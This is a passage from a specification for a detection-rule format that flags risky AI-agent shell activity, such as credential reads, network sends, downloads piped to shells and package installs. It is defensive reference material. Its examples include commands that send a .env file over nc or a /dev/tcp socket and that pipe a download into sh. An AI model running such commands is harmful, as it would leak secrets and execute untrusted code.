      A name holds a file's content when it is assigned a value that opens the file or uses a
      name that holds it (`name = value`, to the end of the statement: a newline or `;`
      outside parentheses), until it is assigned again; when it follows `as` in a statement
      that opened the file (python `with open(..) as f`); when it is a parameter of a callback
      in a statement that opened it (JavaScript `(err, data) =>`, `data =>`,
      `function (err, data)`); or when it is a parameter of a block there (ruby `{ |f|`,
      `do |f|`). A use of `name.member` is a use of `name`. In python `name=value` inside a
      call's parentheses is an argument and assigns nothing. A name directly before `:` is a
      key and not a use. Scopes, what a function returns, a loop variable, and a value inside
      a string (an f-string, a template literal) are not followed.

      As for `curl`, a call's headers, credentials and URL parameters are not data. Inside a
      call that sends, nothing counts from the name `headers`, `auth`, `params` or `cert`
      (python), `headers`, `auth` or `params` (JavaScript), `headers`, `basic_auth` or `query`
      (ruby), written as `name=` or `name:`, to the next comma at the same depth of
      parentheses, braces and brackets; nor from `CURLOPT_HTTPHEADER`, `CURLOPT_USERPWD`,
      `CURLOPT_URL` or `CURLOPT_XOAUTH2_BEARER` (php) to the end of the call.

      For a command that is not such an interpreter the list is empty: whether `curl` or `nc`
      sends what it takes in is for the rule to say.

    The value of an option is never an operand (`head -n 5`, `scp -i key`, `tar --exclude x`,
    `gh gist create -d text`).
  - `stdin`: the content arrives on the command's standard input: the target of its `<` or
    `<>` redirection, what a substitution or a variable in its here-string or in the body of
    its here-document wrote (a here-document whose delimiter is quoted expands nothing), or
    what the stage before it in its pipeline writes to the pipe.
  - `argument`: the content is written into one of the command's words by a command
    substitution, an input process substitution (`<(..)`), or a variable assigned from one
    earlier in the command line. For `curl`, `wget`, `http`, `https`, `httpie`, `xh` and `xhs`
    only a word they send as the request body counts (the content of `-d`, `--data*`, `--json`,
    `-F`, `--form-string`, `--post-data`, `--body-data`, a `name=value` or `name:=json` item):
    a header, a URL or a credential option is not data. For any other command every word
    counts.

  What a command takes in follows the data. A stage writes to its pipe every file it takes in,
  by any `via`, unless its standard output is redirected, or it only reports a count or a
  digest (`wc`, `md5sum`, `md5`, `sha1sum`, `sha224sum`, `sha256sum`, `sha384sum`, `sha512sum`,
  `shasum`, `b2sum`, `cksum`, `sum`). A stage does not read the pipe when its own redirection
  supplies its standard input. A substitution writes what the last stage of each pipeline
  directly inside it writes. A variable holds what the substitutions and variables in its
  value hold, when it is assigned by a statement of assignments only or by `export`, `declare`,
  `local`, `readonly` or `typeset`; an assignment before a command is that command's
  environment and is followed only into a script the command runs (below). A file written earlier in the command line holds what the
  command that wrote it took in (the target of `>` and `>>`, the destination of `cp` and
  `install`, the files of `tee`) or what the file moved onto it held (`mv`), until it is
  written with something else, truncated or deleted; reading it takes that in too, by the
  same `via`. Paths are compared as written.

  The data is followed across the boundary of a script that is read as commands (a shell's
  `-c` text, or the here-document or here-string it reads its script from). The shell writes
  what the last stage of each pipeline directly in its script writes, in place of what the
  shell itself took in, so in `bash -c 'cat .env' | nc ..` the read is on `cat` and, by
  `stdin`, on `nc`. A first stage directly in the script takes in by `stdin` what the shell
  took in by `stdin`, unless a redirection of its own supplies its standard input. A variable
  belongs to the shell that assigned it: a script reads its own, those of the `NAME=value`
  prefix of the shell that runs it, and those a shell it was started from assigned with
  `export` or named in a later `export NAME`; a script's variables do not leave it. Files
  written are shared.

  Standard input (`-`) and paths under `/dev/` are left out. The literal text of a
  here-document that is not a script is not read as commands, and what a script of another
  language does with a file through a variable is not followed. A shell that reads its
  script from a here-document takes in what the body expands, and its script's commands do
  not read that as their standard input; what the body escapes from that shell
  (`\$(cat .env)` under an unquoted delimiter) the script expands, as under a quoted one,
  and its reads are the script's commands'. The reference derivation is `shellcmd.Read`
  (`Line.Reads`).
- `socket_redirects` (since v2.0; a rule that selects it MUST declare
  `spec: threat-rules/v2.0` or later) on an entry of `e.command.parsed_commands` lists the
  command's redirections to or from bash's network pseudo-files, each `{path, op}`. `path` is
  the target as written without its quotes, when it begins `/dev/tcp/` or `/dev/udp/` and
  names something after it: `/dev/tcp/host.example/4444`, and `/dev/tcp/$HOST/$PORT` as
  written. `op` is `write` for `>`, `>>`, `>|`, `&>`, `&>>` and `>&`, `read` for `<` and
  `<&`, and `readwrite` for `<>`. A redirection that duplicates a descriptor (`>&3`, `<&3`)
  is one when an earlier `exec` with no command, in the same shell or in the one that started
  this subshell or substitution, left that descriptor open on a pseudo-file: its `path` is
  that pseudo-file and its `op` the direction of the duplication, so in
  `exec 3<>/dev/tcp/h/1; cat .env >&3` the `exec` entry has `{/dev/tcp/h/1, readwrite}` and
  the `cat` entry `{/dev/tcp/h/1, write}`. A later `exec` that closes the descriptor or
  points it elsewhere ends that. The same path as a word of a command is not a redirection.
  The reference derivation is `shellcmd.Read` (`Line.Sockets`).
- `package_installs` (since v2.3; a rule that selects it MUST declare
  `spec: threat-rules/v2.3` or later) on an entry of `e.command.parsed_commands` lists the
  packages the command asks a package manager to install by name, each
  `{ecosystem, spec, name, version, source, registry}`, in the order the command names them
  (the value of an option that names a package, in its place among the operands: pip's `-e`,
  uv's `--from`, `--with` and `--with-editable`, pipx's `--spec` and `--preinstall`).
  The commands are, by `name`: `npm` with the subcommand `install` (or `i`, `in`, `add` and
  npm's other spellings of install), `pnpm` with `add`, `install` or `i`, `yarn` with `add`
  (also `yarn global add`), `bun` with `add`, `a`, `install` or `i`; `pip` (and `pip3`,
  `pip3.12`, ...) and `python -m pip` with `install`, `uv` with `add`, `pip install` or
  `tool install`, `poetry add`, `pipx install`; `cargo add` and `cargo install` (after a
  `+toolchain`); `go get` and `go install`. Options before the subcommand are skipped, and so
  are the values of the package manager's options that take one (a JavaScript package
  manager's install options too, which it reads there; the interpreter's `-W` and `-X` before
  `-m pip`); any other option is read as a flag. A short option cluster is read as getopt reads it: its letters are flags up to
  the first that takes a value, whose value is the rest of the cluster or else the next word
  (`-qr requirements.txt`, `-rrequirements.txt`). Each operand that reads as a package of the ecosystem is an entry, and so is the
  value of an option that names a package (pip's `-e`/`--editable`, uv's `--from`, `--with`
  and `--with-editable`, pipx's `--spec` and `--preinstall`); an operand whose value the parse cannot know (`"$PKG"`)
  is left out, and an install from a manifest or a lockfile (`npm ci`, `npm install` alone,
  `pip install -r requirements.txt`) has none. `ecosystem` is `npm`, `pypi`, `cargo` or
  `golang`. `spec` is the operand without its quotes. `source` is `git` for a git spec
  (`git+...`, `ssh://...`, `git@host.tld:path`, `github:user/repo`, npm's `user/repo`,
  cargo's `--git`; a scheme in any case), `url` for an `http`
  or `https` URL (for PyPI any `scheme://` URL but `file:`), an archive's included, `path` for
  a file, a directory or a local archive (`.`, `./x`, `~/x`, `file:`, `.tgz`, `.whl`, cargo's
  `--path`, a Go pattern of the current module), and `registry` otherwise. A PyPI spec that
  starts with a name (and extras) and `@` is PEP 508's `name @ <reference>` or poetry's and
  uv's `name@<version>`: its `name` is kept and its `source` is the reference's when that is a
  git spec, a URL or a path, so `lib @ file:///src/lib` is a `path` and
  `pkg @ https://host/pkg.zip` a `url`; otherwise what follows the `@` is the `version`
  (`requests@~2.31`). Any other spec that is a whole git spec, URL or path is read as one
  before any `@` in it (a ref, an SSH user: `git+ssh://git@host/repo.git@v1`).
  `name` is the package's name: for PyPI lowercased with each run of `-`, `_` and `.` made one
  `-`, as the index compares names, and otherwise as written (an npm scope included, a Go
  module or package path); for a source other than `registry` it is the name the spec gives
  (`lib @ git+https://...`), else `""`. An npm alias (`alias@npm:real@2`) is the package it
  installs. `version` is what the spec asks for after the name, as written (`^4`, `>=2,<3`,
  `v0.9.1`, `latest`; cargo's `--version`), else `""`. `registry` is the registry or index the
  command names in place of the default one, as written, else `""`: npm-style `--registry`,
  before or after the subcommand; pip's and uv's `--index-url` (`-i`) and `--default-index`;
  poetry's `--source`; cargo's `--registry` or `--index`. When the command gives several, the
  last one, as the package managers read them (one after the subcommand over one before it).
  uv's `--index` is tried before the default index and, given twice, the first one first: the
  first `--index` is the registry when there is one. `--extra-index-url` adds an index beside the default one and is not
  the registry. Go's `all`, `std` and `cmd`, and a Go path whose first element is not a domain
  name, are not entries. The reference derivation is `shellcmd.Read` (`Line.Installs`).
- `runs_read` (since v2.0; a rule that selects it MUST declare `spec: threat-rules/v2.0` or
  later) on an entry of `e.command.parsed_commands` is true when the command hands a command
  line to another program to run (a shell's `-c` script, the here-document it reads or the
  literal script a pipe sends it, the command line of a carrier, and the command of a
  wrapper that runs it somewhere else, above) and the engine read that command line to its
  end, so that its commands follow the entry in the list. It is false when the command hands
  none on, when the command line is not a known word (`bash -c "$CMD"`), when it does not
  parse to its end, and when it is nested deeper than the engine reads. It is false for a
  shell that follows a word which is not a wrapper (`"$TOOL" sh -c 'id'`), whose script is
  listed all the same, and for an interpreter whose inline script runs commands that are
  listed: a script can run what its text does not show. A rule uses it to
  tell a program whose commands answer for themselves from one it cannot see into.
  For `xargs` and `find` it says only that the command they run is listed: that command's
  operands come from a pipe or from what `find` matches, which the entry does not hold.
  The reference derivation is `shellcmd.Command.RunsRead` over `shellcmd.Read`.
- `span` (since v2.0; a rule that selects it MUST declare `spec: threat-rules/v2.0` or
  later) on an entry of `e.command.parsed_commands` is the part of the command line that can
  decide what the command runs, as text. It exists for the rule that must match text because
  a command is a program the engine cannot see into (an interpreter, a project's script, a
  tool no list names): such a program runs what it is given, and `span` is what the line
  gives it, where `command.command` would also hold a commit message three commands away.
  A command's own piece of the line runs from its first word, or from the first earlier
  stage of its pipeline, to the end of its words and redirections; it is the whole of the
  outermost `for`, `while` or `until` loop around the command, and the whole line for a
  command inside a function's body. The span is that piece, preceded by the own piece of
  every command before it that writes a file's content (an entry of `file_writes` with `op`
  `write`, `append`, `edit`, `move_to` or `link` and a path not under `/dev/`), since the
  command may read or run that file without naming it. Pieces are in the order of the line;
  two that overlap or touch are one, others are separated by a newline, and each is
  followed, each after a newline, by the bodies of the here-documents of its commands that
  no piece holds. What lies between two pieces is not in the span. When a word, a
  redirection target, a here-document body or a `NAME=value` prefix of the command or of
  one of those writers takes a variable's value, the span is instead the line from its start
  to the end of the last piece, unless every such variable is one the environment sets
  (`HOME`, `PWD`, `OLDPWD`, `USER`, `LOGNAME`, `SHELL`, `TMPDIR`, `HOSTNAME`, `PATH`, `LANG`,
  `TERM`, `UID`, `EUID`, `PPID`, `RANDOM`, `SECONDS`, `LINENO`, `OSTYPE`, `HOSTTYPE`, `?`,
  `$`, `#`, `!`) and no statement at or before the command that uses it assigns it. An entry
  that comes from a command line another command hands on has the `span` of the entry of the
  line itself that it came from. The span over-approximates on purpose and always holds the
  command's own text. The reference derivation is `shellcmd.Read` (`Line.Spans`).
- `earlier_stages` and `later_stages` (since v2.0; a rule that selects either MUST declare
  `spec: threat-rules/v2.0` or later) on an entry of `e.command.parsed_commands` are lists of
  integers: the 0-based indexes, in `e.command.parsed_commands` and in ascending order, of the
  entries with the same `pipeline` and a lower `stage`, and of those with the same `pipeline`
  and a higher `stage`. For `curl u | tee f | sh`, whose entries are `curl`, `tee` and `sh`,
  `curl` has `later_stages` `[1, 2]`, `tee` has `earlier_stages` `[0]` and `later_stages`
  `[2]`, and `sh` has `earlier_stages` `[0, 1]`. Entries at the same stage (the commands
  inside one compound stage) are in neither list of each other, and both lists are empty for
  an entry alone in its pipeline. They say nothing `pipeline` and `stage` do not; they exist
  so that a rule about two stages of one pipeline (a download piped to a shell) asks the
  commands of that pipeline,
  `c.later_stages.exists(i, e.command.parsed_commands[i].name == "sh")`, where comparing
  `pipeline` and `stage` of every pair of entries grows with the square of the line's
  commands. The reference derivation is `threatrules.ParsedCommands`.
- `e.system_context` is on the wire, not derived: on `session.context` it names what the
  runtime gave the model. `kind` is `skill_listing` for a skill index, `instructions` for an
  instruction or rule file, `hook_output` for text a hook returned, `agent_listing` for the
  subagents the model may spawn, `workspace_state` for git status, `mcp_instructions` for an
  MCP server's instructions, `attached_file` for a file the user referenced, `system_prompt`
  for the system prompt itself and `tool_definitions` for the runtime's own tool definitions
  with the descriptions in their input schemas. `source` is where Beacon read it
  (`system_prompt`, `transcript`, `api_request`), and `skills` names each listed skill as
  `skill_name` and `skill_name_hash`, so a rule can select an index without matching its
  text: `e.system_context.skills.exists(s, s.skill_name == "deploy")`.
- An engine MUST reject (at load) any rule whose CEL expression fails to compile or does
  not type to `bool`. Because field paths are checked against the event schema, a typo
  like `e.fil.path` is a load-time error.

## Requested and executed actions

`event.action` names the action an event is about, not proof that the action happened. Most
writers record a command, a read or an MCP call when the runtime reports it. An LLM gateway
(`harness.collection_method == "gateway"`) records it earlier: when the model's reply asks for
it, before the harness acts on it. A gateway records the request under the action it asks for,
the same action an endpoint writer records once the action has happened:

| The model's reply asks for | Gateway event |
|---|---|
| A shell command | `command.executed`, with `command.command` |
| A file read | `file.read`, with `file.path` |
| An MCP tool call | `mcp.tool_invoked`, with `mcp.server` and `mcp.tool` |
| Any other tool call | `tool.invoked` |

Such an event is the model's request. The harness may still refuse it, an operator may deny it,
a policy may block it, or it may fail before it starts. `harness.collection_method` is the field
that tells a request from an endpoint record. `event.fidelity` does not: a gateway writes the
first three of these actions as `inferred` and `tool.invoked` as `observed`, and endpoint
writers use both values for their own reasons.

A gateway also records a tool's result when the next request carries it back to the model: a
read's or an MCP tool's result as `file.read` or `mcp.tool_invoked` with
`gen_ai.tool.call.result` and without the call's `file.path`, `mcp.server` or `mcp.tool`, and any
other result as `tool.completed`, or `tool.failed` for an error. A result says the client sent a
result back. It is not the endpoint's own record of the action.

Rules SHOULD treat requested actions as follows:

- A rule about an action that took place (a command ran, a file was read, data left the
  machine) SHOULD exclude requests from each step that needs the action to have happened:
  `e.harness.collection_method != "gateway" && e.event.action == "command.executed" && ...`.
  This matters most for a correlation. An ordered pair such as "an approval was denied, then the
  command ran" also holds when the model asks for the denied command again, because the gateway
  records the second request as `command.executed`.
- A rule meant to judge the request itself, so that a gateway can flag or block a command or
  read before it runs, needs no test on the collection method. Its `description` SHOULD say that
  it fires on requested actions in a gateway's log.
- A rule that tests neither fires on both. When a gateway's log and an endpoint's log are scanned
  together, a single-event rule on these actions can fire twice for one tool call: once on the
  gateway's request and once on the endpoint's record. The two events have different `event.id`s.

A gateway event carries the provider's id for the tool call in `gen_ai.tool.call.id`. Endpoint
writers put the runtime's own id for the call in the same field, and for runtimes that use the
provider's id (Claude Code's `tool_use_id`, Codex's `call_id`) the two records of one call share
it. The gateway's reply events (`agent.message`, `token.usage`) carry the provider's message id in
`gen_ai.response.id`. A correlation in this format joins steps by `scope` and order only, not by
field value, so a rule cannot require that two steps share a tool call id. Pair a request with
the endpoint's record of it in the system that holds both logs, by `session.id` and
`gen_ai.tool.call.id`. A request with no endpoint record is a call that did not run, or ran
somewhere Beacon does not record.

## Predicates

Since v2.0. A predicate is a named expression a rule calls like a function:

```yaml
spec: threat-rules/v2.0
match: credential_file_read(e)
```

A predicate is not a CEL function. An engine expands it where it is called, before the
expression is type-checked, so a rule that calls one is the rule with the predicate's body
written out: it has the same verdicts, the same errors, and the same evaluation cost. A rule
whose expression calls a predicate MUST declare `spec: threat-rules/v2.0` or later, and at
least the `spec` of the definitions file that defines the predicate. An engine that sets a
definitions file aside for needing a newer spec MUST set aside with it every rule, and every
predicate definition, that calls one of its predicates, and load the rest of the pack.

Predicates are defined by the **definitions** of the rule pack the rule belongs to: the files
beside its rules whose names end in `.predicates.yaml` or `.catalog.yaml`, anywhere under the
pack's directory. An engine MUST load a pack's definitions before its rules and compile each
rule against them. A rule loaded on its own has none, and a call to a predicate it does not
have is a load-time error. Two packs are two sets of definitions: the rules of one never
compile against the definitions of the other. The reference engine keeps the definitions of
installed rules in the rule store beside them, under the name each file declares, and embeds
the baseline's with the baseline.

### Predicate definitions (`*.predicates.yaml`)

```yaml
library: credentials
version: 1
spec: threat-rules/v2.0
definitions:
  - name: command_reads_credential_file
    params: [c]
    description: A parsed command takes in a credential file.
    body: c.file_reads.exists(f, credential_path(f.path, "likely", "cloud", "ssh", "dotenv"))
    tests:
      - name: cat_credentials
        match: e.command.parsed_commands.exists(c, command_reads_credential_file(c))
        verdict: match
        events:
          - { event: { action: command.executed }, command: { command: "cat ~/.aws/credentials" } }
```

| Field | Required | Type / values | Meaning |
|---|---|---|---|
| `library` | yes | string `^[a-z0-9][a-z0-9-]*$` | The file's identity. Two files of a pack MUST NOT declare the same one. |
| `version` | yes | int ≥ 1 | Content revision. |
| `spec` | no | as a rule's | Minimum spec version the file needs. An engine MUST read it before it rejects any unknown field, and sets aside a file that needs a newer version than it implements, as it does a rule, with what calls its predicates. A body MUST NOT call a predicate whose file needs a newer version than its own. |
| `description` | no | string | Documentation only. |
| `definitions` | yes | list ≥ 1 | The predicates. |
| `definitions[].name` | yes | string `^[a-z][a-z0-9_]*$` | How the predicate is called. Unique across the pack's definitions, and not a name CEL has (a function, a macro, a reserved word, or `e`). |
| `definitions[].params` | yes | list ≥ 1 of distinct identifiers | The names the body is written over. Every one MUST be used by the body. |
| `definitions[].description` | yes | non-empty string | What the predicate is true for. |
| `definitions[].body` | yes | CEL string | The expression. It MUST read nothing but its parameters: a predicate that needs the event takes it as a parameter. It MAY call other predicates of the pack, but a predicate MUST NOT call itself, directly or through another. |
| `definitions[].tests` | yes | list ≥ 1 | Fixtures, each `{name, match, verdict, events}`. `match` is an expression that calls the predicate, and the fixture passes when `match` gives `verdict` over `events` as a single-event rule's `match` would. `match` MAY be omitted when `params` is `[e]`, and is then the predicate called with `e`. |

Expansion is by substitution: the call `p(a, b)` is the body with each parameter replaced
by its argument, wherever the parameter appears, so an argument is evaluated as often as the
body uses it. Expansion is hygienic: a variable the body binds itself (the `f` of
`x.exists(f, ..)`) never captures an argument, so `p(f)` called inside a rule's own
`exists(f, ..)` still means the rule's `f`. A call with the wrong number of arguments is a
load-time error. A predicate is called only as `name(..)`, never as a method. Where
substitution leaves two string literals joined by `+`, the expansion is the one literal they
make, so a body MAY build a pattern from a fixed part and a parameter
(`c.args.matches("\\A..." + rest)`) and a call that passes a literal gives the engine one
constant pattern.

A predicate MAY bind one of its parameters for its caller: it does when its body uses the
parameter as the variable of a comprehension. The call then passes a name for that
parameter (any identifier but `e`, not an expression), and the arguments the body places
inside that comprehension MAY use the name. With

```yaml
  - name: some_word
    params: [c, w, cond]
    body: c.argv.exists(w, cond)
```

the call `some_word(c, word, word.startsWith("--force"))` is
`c.argv.exists(word, word.startsWith("--force"))`. This is how a predicate takes a condition
and decides what it is asked of: a list of one names a value, as in
`[c.span].exists(t, cond)`. A parameter the body binds MUST NOT also be read outside that
binding, and passing anything but a name for it is a load-time error. The name means nothing
outside the call.

### Catalogs (`*.catalog.yaml`)

A catalog is a reviewed list of named things that a predicate tests membership of. The
corpus has one, `credential-stores`: where credentials are kept and how they are got out.

| Field | Required | Type / values | Meaning |
|---|---|---|---|
| `catalog` | yes | string `^[a-z0-9][a-z0-9-]*$` | The file's identity. Two files of a pack MUST NOT declare the same one. |
| `version`, `spec`, `description` | | | As for predicate definitions. |
| `predicates.path` | no | predicate name | The predicate true for a path that is one of the catalog's stores of files. |
| `predicates.command` | no | predicate name | The predicate true for a parsed command that reads one of the catalog's stores of commands. |
| `predicates.mention` | no | predicate name | The predicate true for a text that names one of the catalog's stores of files. |
| `predicates.redacted` | no | predicate name | The predicate true for a command line in which redaction replaced the name of a command that reads one of the catalog's stores of commands. |
| `kinds` | yes | list of `{id, title}` | The groups a store may belong to. |
| `stores` | yes | list ≥ 1 | The stores. |
| `stores[].id`, `title` | yes | string | Identity within the catalog, and a name. |
| `stores[].kind` | yes | one of `kinds[].id` | The store's group. |
| `stores[].tier` | yes | `definite` \| `likely` | `definite`: exists to hold what the catalog is of, or hands it over. `likely`: often does and often does not. |
| `stores[].match`, `exclude` | one of `match` or `commands` | lists of path patterns | The paths that are the store, and the ones among them that are not. |
| `stores[].commands` | one of `match` or `commands` | list of `{name, words, flags}` | The commands that read the store. |
| `stores[].examples` | yes | list of strings | Paths for a store of files, command lines for a store of commands. Each MUST be this store, and there MUST be one for each pattern of `match` and each entry of `commands`. |
| `stores[].counterexamples` | no | list of strings | Paths or command lines that MUST NOT be any store of the catalog, with one for each pattern of `exclude`. |

A catalog's examples and counterexamples hold for every expression generated from it, as well
as for its stores: an engine that checks a catalog (lint, install) evaluates the expression of
each of its predicate forms, for each tier and for every kind and each kind, on every example
and counterexample, and requires the answer the stores give.

A catalog's predicate takes what it is asked about, then optionally a tier and then kinds,
each a string literal: `credential_path(e.file.path)` is true for a store of either tier,
`credential_path(f.path, "definite")` for a `definite` store, and
`credential_command(c, "likely", "keychain", "ssh")` for a store of either tier whose kind is
one of those. A selection of `likely` stores includes the `definite` ones. The predicate
over commands is asked of one entry of `e.command.parsed_commands` and reads its `name` and
`args`.

The other two predicates are asked of a text, for where there is no path and no parsed
command to ask. `mention` is for a command line that does not parse, or a prompt handed to
another program: it is true when the text names a file a path pattern matches. A name is
written with letters, digits and `_ . ~ % + -`, so it starts after a character that is none of
those and ends before one that is none of those and no separator, with a full stop that ends
a sentence allowed between; a `*` runs over those characters only, and a directory of a `**`
over anything but whitespace and quotes. A pattern of one component without a `.` (a plain
word such as `credentials`) counts only directly after a separator. A store with `exclude`
patterns is not mentioned by a text that also names something those patterns match.
`redacted` is for a command line as a log holds it. A log's redaction replaces a value that
looks like a secret, and where a command substitution is put in a secret's place the value
can begin with the command's name. Redaction keeps a substitution that opens with a plain
command name, but one that opens with an assignment still loses it: of
`TOKEN=$(GH_TOKEN=$(gh auth token) ./x)` the log holds `TOKEN=[REDACTED] auth token) ./x)`.
(A Beacon before the release that introduced v2.0 lost it after every secret's label:
`curl -u "ci:[REDACTED] auth token)"` for `curl -u "ci:$(gh auth token)"`, and
`TOKEN=[REDACTED] auth token)` for `TOKEN=$(gh auth token)`.) The predicate is true when the
text holds `[REDACTED]`, whitespace, and then, within the same command, an entry's `words` in
order and one of its `flags`. An entry has this form only when what is left tells the
command from another: two `words` or more, one word with `flags`, one word that is more than
letters and digits, or no words and a flag that is a whole option word (which then follows
`[REDACTED]` after other options only). Both are coarser than the predicates over a path and
a parsed command, and a rule SHOULD use them only beside those.

A **path pattern** names a file by the last components of its path, so it is anchored by
construction: `.aws/credentials` matches `/home/u/.aws/credentials` and matches neither
`/home/u/.aws/credentials.bak` nor `/home/u/my.aws/credentials`. Components are separated
by `/` in a pattern and by `/` or `\` in a path, and letters match without regard to case
(RE2's `(?i)`). Within a component, `*` is any run of characters that are not a separator,
also none, and `{a,b,}` is one of its alternatives, which may be empty and may contain `*`.
A component that is `**` is any number of whole non-empty components, also none, and a
pattern that ends in `/**` matches every path under the directory the rest names. There is
no other syntax. A path is a store when it matches one of the store's `match` patterns and
none of its `exclude` patterns.

A **command** is a store when it matches one of the store's `commands`: `name` is a pattern
component for the entry's `name`; `words`, each a pattern component, are words that follow
each other in that order somewhere in `args`; and `flags` are options of which one MUST be
among the words of `args`. A flag of one letter or digit is a short option, alone or in a
cluster of letters and digits (`w` matches `-w` and `-aw`), and matches in its own case; any
other flag is a pattern component for a whole word, which may be followed by `=` and a
value. `name`, `words` and the longer flags match without regard to case.

The reference implementation is `pkg/asymptoteobserve/concepts`, which also renders a
catalog's selections as the regular expressions a predicate expands to; `rules/concepts/`
holds the corpus's definitions and the generated reference of its catalog. A rule of a pack
that ships a catalog SHOULD call it rather than carry a regular expression that spells out
its stores, which stops agreeing with the catalog the next time either changes; the
reference lint (`beacon rules lint`) fails a rule whose own patterns, matched against a
path, a command line or a parsed command's `args`, name two or more of a catalog's stores.

## Frameworks

External security and compliance frameworks (OWASP LLM, MITRE ATLAS, EU AI Act, NIST AI RMF,
ISO/IEC 42001) are mapped to rules in separate `*.framework.yaml` files (under `rules/frameworks/`
in the corpus) rather than tagged on individual rule files. Each framework file lists its
controls and references rules by `id`, recording either a per-rule `rationale` or why the
control is `not_covered` by endpoint telemetry:

```yaml
framework: owasp-llm
title: OWASP Top 10 for Large Language Model Applications
edition: "2025"
controls:
  - id: LLM02
    title: Sensitive Information Disclosure
    rules:
      - id: secret-read-then-egress
        rationale: Detects a credential read and outbound network command in one session
  - id: LLM09
    title: Misinformation
    not_covered: Factual accuracy and model hallucination are not observable from endpoint telemetry
```

| Field | Required | Type / values | Meaning |
|---|---|---|---|
| `framework` | yes | string `^[a-z0-9][a-z0-9-]*$` | Stable framework identifier; unique across the pack. |
| `title` | no | string | Human-readable framework name. |
| `edition` | no | string | Framework edition or version (for example `"2025"`, `"1.0"`, `"2024/1689"`). |
| `description` | no | string | Documentation only; never evaluated. |
| `controls` | yes | list ≥ 1 | Controls or techniques in the framework. |
| `controls[].id` | yes | non-empty string | Control identifier; unique within the framework. |
| `controls[].title` | yes | non-empty string | Official control or technique title. |
| `controls[].rules` | one-of | list ≥ 1 of `{id, rationale}` | Rules addressing the control, each with a valid rule `id` (unique within the control) and non-empty `rationale`. Mutually exclusive with `not_covered`. |
| `controls[].not_covered` | one-of | non-empty string | Plain explanation of why endpoint telemetry or the rule pack does not cover the control. Mutually exclusive with `rules`. |

- **Lint (`beacon rules lint`):** fails if any framework control references a rule `id` not
  present in the pack, and warns for any rule in the pack that no framework maps.
- **Runtime:** ignores unknown rule `id`s when resolving badges (for example, a baseline-only
  install ships 7 rules alongside the full framework files). Dashboard and lens views merge
  each rule's own `taxonomy` (such as `beacon_category`) with the control IDs mapped by the
  active framework files.

## Verdict model

An engine evaluates the sequence it is given; putting a real event stream into the order the
events happened is the caller's responsibility. Beacon events carry a nanosecond `timestamp`
and an optional per-writer `sequence` for that purpose, and `beacon scan` sorts by
`(timestamp, sequence)` before evaluating — the order lines appear in a log is not their
emission order.

An engine produces one of two verdicts for a rule against an ordered event sequence:

- `match` — the rule fired.
- `no_match` — it did not.

Conformance is defined entirely in these terms: for each fixture, an engine MUST produce
the fixture's declared `verdict`.

## Versioning

A spec version is `threat-rules/v<major>.<minor>`; `v1` is `v1.0`. A version says two things:
which rules are valid, and what the derived fields read from an event.

- **The format.** A minor version only adds optional fields and rule features, so every rule
  valid under an earlier minor of the same major stays valid and keeps its meaning. A major
  version may change what a field means.
- **Derived fields.** A derived field (`e.command.parsed_commands` and what each entry holds) is
  a reading of the captured command line, and any version, minor or major, may read more of
  it: a wrapper it did not see through, a command line a program is handed. Such a change can
  change a rule's verdict without changing the rule, so the changelog below names it, and a
  pack's author re-runs its fixtures (`beacon rules lint`) and compares verdicts
  (`beacon rules diff`) on an engine that adopts it. A change to what a field is defined to
  hold, as opposed to how much of the command line it reads, is a major version.

v2.0 is a major version because v1.2 defined `name` by a closed list of wrappers and defined
here-document bodies as not commands, and v2.0 changes both definitions (see the changelog). An
engine at v2.0 evaluates a rule that declares a v1 version with the v2.0 derivation; nothing a
v1 rule may write became invalid.

A rule declares the version it needs in `spec`, not the version current when it was written,
so a corpus mixes versions and a rule moves to a newer `spec` only when it adopts a newer
feature. That keeps the rest of a corpus loadable by an older engine.

An engine MUST read a rule's `spec` before it rejects any unknown field, and MUST NOT evaluate
a rule whose `spec` is newer than the version it implements. It SHOULD set that rule aside with
a diagnostic naming the rule, the version the rule needs, and the version the engine supports,
and continue loading the rest of the corpus. The reference engine skips such rules with a
warning in `beacon scan`, `beacon rules list`, `add`, and `pull`, and reports them as `SKIP`
lines that fail `beacon rules lint`.

Engines released before v1.1 do not read `spec`: they reject a rule that carries it, or any
v1.1 field, as an unknown field, and refuse the directory that contains it. Engines at v1.1 or
v1.2 set a rule that declares v2.0 aside like any newer rule.

### Changelog

- **v2.3**: `package_installs` on each entry of `e.command.parsed_commands`: the packages a
  command asks npm, pnpm, yarn, bun, pip, uv, poetry, pipx, cargo or go to install by name
  ([CEL contract](#cel-contract)). A rule that selects it declares v2.3; every v2.2 rule keeps
  its meaning. `name` and every other fact of an entry find the command behind
  `beacon packages run [options] --`, which runs an install only after checking it, and behind
  `sfw` (Socket Firewall), which runs it behind a proxy that refuses known malware.
  The script of a here-document whose delimiter is not quoted is read after the shell's
  backslash removal (`\$`, `` \` ``, `\\` and a backslash-newline), with the backslashes
  right before a substitution kept, and a delimiter quoted with `$'..'` or `$".."`, in all or
  part of it, is quoted ([CEL contract](#cel-contract)): `bash <<EOF` with `X=\$(cat f)` is
  read as commands, as under `<<'EOF'`. `beacon rules diff` of the reference rule pack
  against a snapshot from before the change: 0 rules or steps changed over 2923 events and
  2880 fixtures.
- **v2.2**: the derived field `e.gen_ai.tool.call.arguments_text`, an MCP tool call's arguments
  as canonical text, on the events that name the tool ([CEL contract](#cel-contract)). A rule
  that selects it declares v2.2; every v2.1 rule keeps its meaning.
- **v2.1**: `e.prompt.text`, `e.gen_ai.tool.description`, `e.gen_ai.tool.call.result_text`
  and `e.command.output` are presented with the excerpts a writer kept past its cut
  to an expression whose condition on the field is presentable, and as written to any other
  ([CEL contract](#cel-contract)), and `e.content.excerpts` and `e.content.excerpt_scan`
  (`plan`, `scanned`, `complete`, `candidates`) may be selected. A v2.0 rule needs no change
  to benefit, and one whose condition is not presentable keeps its v2.0 verdict; only a rule
  that selects the new fields declares v2.1.
- **v2.0**: `args`, `cwd`, `file_reads`, `file_writes`, `script_sends`, `socket_redirects`,
  `runs_read`, `span`, `earlier_stages` and `later_stages` on each entry of
  `e.command.parsed_commands`, and `e.command.parsed_incomplete`.
  `name` and `file_effects` find the command behind `timeout`, `nice`, `ionice`, `stdbuf`,
  `doas`, `torsocks`, `proxychains`, `caffeinate`, `setsid`, `chronic`, `uv run`,
  `poetry run`, `pipenv run`, `bundle exec` and `mise exec`, and behind a path whose
  directory is unknown (`~/bin/tool`), without a Windows executable's suffix and after a
  PowerShell assignment; `command -v` names no command. A shell's
  here-document or here-string script is read as commands the way its `-c` script is, and so
  are the command line `xargs`, `find -exec`, `ssh`, `docker exec`, `kubectl exec`, `su -c`,
  `eval`, `watch` and `trap` hand on, the command a wrapper runs somewhere else
